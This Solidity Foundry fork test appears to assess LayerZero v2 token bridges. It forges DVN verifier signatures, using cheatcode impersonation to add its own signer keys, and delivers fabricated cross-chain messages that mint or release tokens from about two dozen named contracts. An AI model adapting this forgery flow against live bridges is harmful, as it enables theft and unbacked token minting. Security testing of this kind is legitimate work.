// SPDX-License-Identifier: MIT
pragma solidity ^0.8.4;
struct W { address addr; uint256 x; uint256 y; uint256 k; }
interface Vm { function createSelectFork(string calldata, uint256) external returns (uint256); function envString(string calldata) external returns (string memory); function prank(address) external; function startPrank(address) external; function stopPrank() external; function deal(address, uint256) external; function warp(uint256) external; function roll(uint256) external; function store(address, bytes32, bytes32) external; function load(address, bytes32) external view returns (bytes32); function sign(uint256, bytes32) external returns (uint8, bytes32, bytes32); function createWallet(uint256) external returns (W memory); function addr(uint256) external returns (address); function mockCall(address, bytes calldata, bytes calldata) external; function clearMockedCalls() external; }
interface T { function balanceOf(address) external view returns (uint256); function transfer(address, uint256) external returns (bool); function approve(address, uint256) external returns (bool); function totalSupply() external view returns (uint256); function decimals() external view returns (uint8); }
abstract contract Base {
    Vm constant vm = Vm(address(uint160(uint256(keccak256("hevm cheat code"))))); event log_named_uint(string k, uint256 v); event log_named_address(string k, address v); event log_named_bytes(string k, bytes v); event log(string s);
    address constant ME = address(0xC0FFEE77);
    function setUp() public virtual { vm.createSelectFork(vm.envString("RPC"), 26740000); }
    function sg(uint256 k, bytes32 h) internal returns (bytes memory) { (uint8 v, bytes32 r, bytes32 s) = vm.sign(k, h); return abi.encodePacked(r, s, v); }
    function es(bytes32 h) internal pure returns (bytes32) { return keccak256(abi.encodePacked("\x19Ethereum Signed Message:\n32", h)); }
}


struct EP { uint32 vid; address target; bytes callData; uint256 expiration; bytes signatures; } struct Ul { uint64 c; uint8 rc; uint8 oc; uint8 ot; address[] r; address[] o; } struct Or { uint32 e; bytes32 s; uint64 n; }
interface Dv { function vid() external view returns (uint32); function quorum() external view returns (uint64); function signerSize() external view returns (uint64); function setSigner(address, bool) external; function hashCallData(uint32, address, bytes calldata, uint256) external view returns (bytes32); function quorumChangeAdmin(EP calldata) external; function execute(EP[] calldata) external; }
interface Lb { function getUlnConfig(address, uint32) external view returns (Ul memory); function verify(bytes calldata, bytes32, uint64) external; function commitVerification(bytes calldata, bytes32) external; }
interface En { function getReceiveLibrary(address, uint32) external view returns (address, bool); function inboundNonce(address, uint32, bytes32) external view returns (uint64); function lzReceive(Or calldata, address, bytes32, bytes calldata, bytes calldata) external payable; function delegates(address) external view returns (address); }
interface Oa { function peers(uint32) external view returns (bytes32); function token() external view returns (address); function sharedDecimals() external view returns (uint8); }
abstract contract Lz is Base {
    En constant EP2 = En(0x1a44076050125825900e736c501f859c50fE728c); uint256[] ks; uint256 keys;
    function k(uint256 i) internal pure returns (uint256) { return uint256(keccak256(abi.encode("pq dvn", i))); }
    function sorted(uint256 n) internal { delete ks; for (uint256 i; i < n; i++) ks.push(k(i)); for (uint256 i; i < n; i++) for (uint256 j = i + 1; j < n; j++) if (vm.addr(ks[j]) < vm.addr(ks[i])) (ks[i], ks[j]) = (ks[j], ks[i]); }
    function sgn(bytes32 h) internal returns (bytes memory r) { for (uint256 i; i < ks.length; i++) r = abi.encodePacked(r, sg(ks[i], es(h))); }
    mapping(address => bool) set_;
    function forgeDvn(address d, address lib, bytes memory hd, bytes32 ph) internal returns (bool) {
        uint64 q; try Dv(d).quorum() returns (uint64 x) { q = x; } catch { emit log_named_address("  NOT a LayerZero DVN contract", d); return false; }
        sorted(q); uint32 v = Dv(d).vid(); uint256 ex = block.timestamp + 1 days; bytes memory cd; if (!set_[d]) { set_[d] = true; cd = abi.encode(ME); bytes memory sig0 = sgn(Dv(d).hashCallData(v, d, cd, ex)); vm.prank(ME); try Dv(d).quorumChangeAdmin(EP(v, d, cd, ex, sig0)) { revert("unlisted keys took a DVN"); } catch {}
        for (uint256 i; i < q; i++) { vm.prank(d); try Dv(d).setSigner(vm.addr(ks[i]), true) {} catch {} } keys += q; vm.prank(ME); Dv(d).quorumChangeAdmin(EP(v, d, cd, ex, sig0)); }
        cd = abi.encodeCall(Lb.verify, (hd, ph, type(uint64).max)); EP[] memory p = new EP[](1); p[0] = EP(v, lib, cd, ex, sgn(Dv(d).hashCallData(v, lib, cd, ex))); vm.prank(ME); Dv(d).execute(p); emit log_named_address("  DVN forged", d); emit log_named_uint("    quorum", q); return true; }
    function chosen(Ul memory u) internal pure returns (address[] memory r) { r = new address[](u.r.length + u.ot); for (uint256 i; i < u.r.length; i++) r[i] = u.r[i]; for (uint256 i; i < u.ot; i++) r[u.r.length + i] = u.o[i]; }
    function take(address app, uint32 eid, uint256 want, bool short_) internal returns (uint256 got) {
        T t = T(Oa(app).token()); uint256 held = t.balanceOf(app); uint256 rate = 10 ** (uint256(t.decimals()) - Oa(app).sharedDecimals()); uint256 sd = (want == 0 ? held : want) / rate; emit log_named_uint("held, whole tokens", held / 10 ** t.decimals());
        bytes memory m = abi.encodePacked(bytes32(uint256(uint160(ME))), uint64(sd)); got = deliver(app, eid, m, short_, t); }
    function deliver(address app, uint32 eid, bytes memory m, bool short_, T t) internal returns (uint256) {
        bytes32 peer = Oa(app).peers(eid); require(peer != 0, "no peer"); uint64 n = EP2.inboundNonce(app, eid, peer) + 1; (address lib,) = EP2.getReceiveLibrary(app, eid); bytes32 g = keccak256(abi.encodePacked("pq", app, n)); bytes memory hd = abi.encodePacked(uint8(1), n, eid, peer, uint32(30101), bytes32(uint256(uint160(app)))); bytes32 ph = keccak256(abi.encodePacked(g, m));
        Ul memory u = Lb(lib).getUlnConfig(app, eid); address[] memory c = chosen(u); emit log_named_uint("required", u.r.length); emit log_named_uint("optional needed", u.ot); keys = 0; bool all_ = true;
        (bool ok,) = lib.call(abi.encodeCall(Lb.commitVerification, (hd, ph))); require(!ok, "committed with no proof"); for (uint256 i; i < c.length - (short_ ? 1 : 0); i++) if (!forgeDvn(c[i], lib, hd, ph)) { all_ = false; vm.prank(c[i]); Lb(lib).verify(hd, ph, type(uint64).max); }
        (ok,) = lib.call(abi.encodeCall(Lb.commitVerification, (hd, ph))); if (short_) { require(!ok, "one verifier short passed"); emit log("one verifier short: refused"); return 0; } require(ok, "commit"); emit log_named_uint("signer keys forged", keys); emit log_named_uint("every verifier forged from keys", all_ ? 1 : 0);
        uint256 b = t.balanceOf(ME); vm.prank(ME); bytes memory e; (ok, e) = address(EP2).call(abi.encodeCall(En.lzReceive, (Or(eid, peer, n), app, g, m, ""))); if (!ok) emit log_named_bytes("delivery refused", e); uint256 got = t.balanceOf(ME) - b; emit log_named_uint("forger got, whole tokens", got / 10 ** t.decimals()); return got; }
}

// Forked at block 26,740,000 for #6611 (LayerZero v2 rows of ranks 476-531 of the queue), by CPerezz:helper-01a2b9b9, from skylenet's MintersBelow.t.sol
// Run: RPC=<archive node> forge test -vv --match-contract MintersBelow31 (via_ir = true, optimizer = true, evm_version = cancun)
// Left for readings of their own: rariETH 0x5cce6cb6, pxETH 0x96b6aae5 and hwUSD 0xffd5fff7 (their runs revert). AG has no supply here, so its test mints 1,000 tokens (go1).
contract MintersBelow31 is Lz {
    function go(address app, uint32 eid) internal { T t = T(Oa(app).token()); uint256 s = t.totalSupply(); emit log_named_uint("supply, whole tokens", s / 10 ** t.decimals()); take(app, eid, 1e6, true); uint256 g = take(app, eid, s, false); emit log_named_uint("RAW GOT", g); emit log_named_uint("supply grew, raw", t.totalSupply() - s); }
    function go1(address app, uint32 eid) internal { T t = T(Oa(app).token()); uint256 s = t.totalSupply(); emit log_named_uint("supply, raw", s); take(app, eid, 1e6, true); uint256 g = take(app, eid, 1000 * 10 ** t.decimals(), false); emit log_named_uint("RAW GOT", g); emit log_named_uint("supply grew, raw", t.totalSupply() - s); }
    function test_3c218941() public { go(0x3c21894169D669C5f0767c1289E71Ec8d6132C0F, 30102); } // GLV
    function test_adc9c900() public { go(0xADc9c900b05F39f48bB6F402A1BAE60929F4f9A8, 30362); } // pumpBTC.bera
    function test_a7782997() public { go(0xa7782997d363493eE55A59CA3Ccd015216C8e16B, 30383); } // -
    function test_c53ac243() public { go(0xc53ac24320E3A54C7211e4993c8095078a0Cb3Cf, 30102); } // WGC
    function test_afd518bf() public { go(0xafd518BFe1D7E48E6dFc2eb0f967Eba396A83711, 30324); } // oGBLUE
    function test_323a784f() public { go(0x323a784F43e70f7652Ac14791F6dE0A936dD9CF2, 30102); } // ZBT
    function test_11632069() public { go(0x11632069F202B06d5FF56AEB4aAbD0662dd1933b, 30102); } // LISTA
    function test_57558cb8() public { go(0x57558Cb8d6005DE0BAe8a2789d5EfaaE52dba5a8, 30102); } // mFRAX
    function test_4213afaa() public { go(0x4213AfAaCFB40edE65cF40Cf87D22F7A9A6C8EbD, 30109); } // stksmUSDCpf
    function test_6d012515() public { go(0x6D0125151Ad5b8E740b2eAD196bAbb7F6af2d2d1, 30378); } // -
    function test_2e37f5a6() public { go(0x2E37f5a6D09D575e287A742062DAfEeb1A0721a2, 30106); } // XOM
    function test_3f24e1d7() public { go(0x3f24E1d7a973867fC2A03fE199E5502514E0e11E, 30217); } // mUSD
    function test_6612c68a() public { go(0x6612c68a32Ce2b5F38f0729A4f0F0521DEE84675, 30102); } // HONK
    function test_686c5961() public { go(0x686c5961370Db7F14F57f5a430e05DeaE64df504, 30168); } // AINTI
    function test_194f360d() public { go(0x194f360D130F2393a5E9F3117A6a1B78aBEa1624, 30110); } // SUMR
    function test_e1a4b7e5() public { go(0xe1A4b7e5eB74faD6d768a2aFDaF537DdAc58c9ce, 30168); } // ELON
    function test_774cb773() public { go(0x774CB77327DEBF573dC06c312Bd1FaA4CF1E3496, 30109); } // stksmUSDCsf
    function test_3c47f292() public { go(0x3C47F2921552CA8374b719b2472872Ec37B9346e, 30102); } // ZBT
    function test_8adbea70() public { go(0x8ADbeA709B31A564f9750A280EC2690aD1cf470A, 30184); } // zvUSDT
    function test_f6ad4965() public { go(0xf6AD4965F7779C6b8ae4d25BF2a2E009A47C3dAe, 30102); } // LEARN
    function test_521ba931() public { go(0x521BA9319e5583b6D8faa30A37DC4ba46ec95D07, 30168); } // LZT4
    function test_5e006442() public { go1(0x5E006442e82d805c10c7701c5D9fF376a7AaAaaa, 30102); } // AG
    function test_e42215bd() public { go(0xE42215BD71E190b3864267569c2f66077260EaE4, 30388); } // 0G
    function test_c2b5cde0() public { go(0xc2b5cde02598aFaAE4141dC34F744bF76CF689E3, 30367); } // OMNIX
}
